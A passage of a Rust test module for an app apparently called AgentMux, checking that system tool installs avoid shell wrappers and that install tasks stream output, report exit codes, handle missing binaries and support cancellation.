        // no entry anywhere in the catalog should ever route through a
        // shell interpreter — every program is the real binary, never
        // "sh"/"bash"/"cmd"/"powershell" wrapping a formatted string.
        let shells = ["sh", "bash", "cmd", "cmd.exe", "powershell", "powershell.exe"];
        for id in ["git", "node", "npm", "python"] {
            if let Some(s) = resolve_windows_step(id, None) {
                assert!(!shells.contains(&s.program.as_str()));
            }
            if let Some(s) = resolve_brew_step(id, None) {
                assert!(!shells.contains(&s.program.as_str()));
            }
            for pm in LinuxPackageManager::ALL_IN_PRIORITY_ORDER {
                if let Some(s) = resolve_linux_step(id, pm, None) {
                    assert!(!shells.contains(&s.program.as_str()));
                    assert_eq!(s.program, "pkexec");
                }
            }
        }
    }

    /// What `spawn_system_install_task` publishes for one run of `program`, in order, as `(data, scopes)` of every
    /// event the broker saw, and whether the claim and the session were let go afterwards.
    #[cfg(unix)]
    struct Run {
        events: Vec<serde_json::Value>,
        scopes: Vec<Vec<String>>,
        claim_released: bool,
    }

    #[cfg(unix)]
    async fn run_install(program: &str, args: &[&str], verify_bin: &str, cancel_after_first_event: bool) -> Run {
        use std::sync::Mutex;
        let broker = Arc::new(Broker::new());
        let seen: Arc<Mutex<Vec<(serde_json::Value, Vec<String>)>>> = Arc::new(Mutex::new(Vec::new()));
        let sink = Arc::clone(&seen);
        broker.add_observer(Arc::new(move |e: &crate::backend::mps::MuxEvent| {
            sink.lock().unwrap().push((e.data.clone().unwrap_or_default(), e.scopes.clone()));
        }));
        let registry = crate::server::install_handlers::InstallSessionRegistry::new();
        assert!(registry.try_claim_system_tool("git"));
        let (cancel_tx, cancel_rx) = tokio::sync::oneshot::channel();
        registry.insert("sysinstall-test".to_string(), cancel_tx);
        let mut step = step();
        step.program = program.to_string();
        step.args = args.iter().map(|a| a.to_string()).collect();
        step.verify_bin = verify_bin.to_string();
        spawn_system_install_task(broker, registry.clone(), "sysinstall-test".to_string(), "git".to_string(), step, cancel_rx);
        if cancel_after_first_event {
            while seen.lock().unwrap().is_empty() {
                tokio::time::sleep(std::time::Duration::from_millis(10)).await;
            }
            assert!(registry.cancel("sysinstall-test"));
        }
        let deadline = std::time::Instant::now() + std::time::Duration::from_secs(20);
        let claim_released = loop {
            let done = seen.lock().unwrap().iter().any(|(d, _)| d["op"] == "done");
            if done && registry.try_claim_system_tool("git") {
                break true;
            }
            if std::time::Instant::now() > deadline {
                break false;
            }
            tokio::time::sleep(std::time::Duration::from_millis(20)).await;
        };
        let seen = seen.lock().unwrap();
        Run { events: seen.iter().map(|(d, _)| d.clone()).collect(), scopes: seen.iter().map(|(_, s)| s.clone()).collect(), claim_released }
    }

    #[cfg(unix)]
    fn lines(run: &Run, stream: &str) -> Vec<String> {
        run.events.iter().filter(|d| d["stream"] == stream).map(|d| d["line"].as_str().unwrap().to_string()).collect()
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_successful_install_echoes_the_command_streams_both_outputs_and_ends_ok() {
        let run = run_install("sh", &["-c", "echo out; echo err 1>&2"], "sh", false).await;
        assert_eq!(run.events[0]["line"], "$ sh -c echo out; echo err 1>&2");
        assert_eq!(run.events[0]["stream"], "stdout");
        assert_eq!(lines(&run, "stdout"), vec!["$ sh -c echo out; echo err 1>&2".to_string(), "out".to_string()]);
        assert_eq!(lines(&run, "stderr"), vec!["err".to_string()]);
        let done = run.events.last().unwrap();
        assert_eq!((done["op"].as_str(), done["ok"].as_bool(), done["sessionId"].as_str()), (Some("done"), Some(true), Some("sysinstall-test")));
        assert!(done["error"].is_null(), "{done}");
        assert!(run.scopes.iter().all(|s| s == &vec!["install:sysinstall-test".to_string()]), "{:?}", run.scopes);
        assert!(run.claim_released, "the tool's claim is let go once it is done");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_failing_install_ends_not_ok_naming_the_exit_code() {
        let run = run_install("sh", &["-c", "exit 3"], "sh", false).await;
        let done = run.events.last().unwrap();
        assert_eq!((done["ok"].as_bool(), done["error"].as_str()), (Some(false), Some("sh exited Some(3)")));
        assert!(run.claim_released);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_program_that_cannot_start_ends_not_ok_naming_it() {
        let run = run_install("/nonexistent/agentmux-install-test", &[], "sh", false).await;
        let done = run.events.last().unwrap();
        assert_eq!(done["ok"].as_bool(), Some(false));
        assert!(done["error"].as_str().unwrap().starts_with("spawn /nonexistent/agentmux-install-test: "), "{done}");
        assert_eq!(run.events.len(), 2, "the echoed command, then the end: {:?}", run.events);
        assert!(run.claim_released);
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_success_whose_binary_this_process_cannot_see_says_to_restart() {
        let run = run_install("sh", &["-c", "true"], "agentmux-no-such-binary-xyz", false).await;
        let note = lines(&run, "stdout").into_iter().find(|l| l.starts_with("Note: ")).expect("a note");
        assert_eq!(
            note,
            "Note: sh finished successfully, but AgentMux's current session doesn't see \"agentmux-no-such-binary-xyz\" yet — restart AgentMux to pick up the updated PATH."
        );
        let done = run.events.last().unwrap();
        assert_eq!(done["ok"].as_bool(), Some(true), "the install itself did succeed");
    }

    #[cfg(unix)]
    #[tokio::test]
    async fn a_cancelled_install_kills_the_program_and_ends_not_ok() {
        let run = run_install("sleep", &["30"], "sh", true).await;
        let done = run.events.last().unwrap();
        assert_eq!((done["ok"].as_bool(), done["error"].as_str()), (Some(false), Some("cancelled")));
        assert!(run.claim_released);
    }
}
